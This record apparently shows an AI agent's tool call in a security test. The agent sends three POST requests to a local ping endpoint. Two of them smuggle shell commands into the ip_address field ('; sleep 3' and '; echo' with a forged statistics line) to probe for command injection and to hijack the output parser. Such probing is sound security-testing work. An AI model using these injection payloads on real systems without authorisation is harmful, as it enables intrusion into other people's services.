# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ping_invalid_host","params":{"form":{"ip_address":"nonexistent.invalid"},"method":"POST","timeout":20,"url":"http://127.0.0.1:32954/ping"},"reason":"基线失败样本：无效主机名时解析器输出，用于区分解析失败与注入生效","tool_name":"do_http_request"},{"identifier":"ping_sleep_timing","params":{"form":{"ip_address":"127.0.0.1; sleep 3"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32954/ping"},"reason":"以 sleep 3 的耗时差异判断是否 shell 命令拼接执行","tool_name":"do_http_request"},{"identifier":"parser_hijack_test","params":{"form":{"ip_address":"a; echo \"1 packets transmitted, 1 received, 1% packet loss\""},"method":"POST","timeout":20,"url":"http://127.0.0.1:32954/ping"},"reason":"让 ping 目标失败后注入伪造统计行，验证解析器是否采用注入行","tool_name":"do_http_request"}],"identifier":"injection_probe_batch"}
```

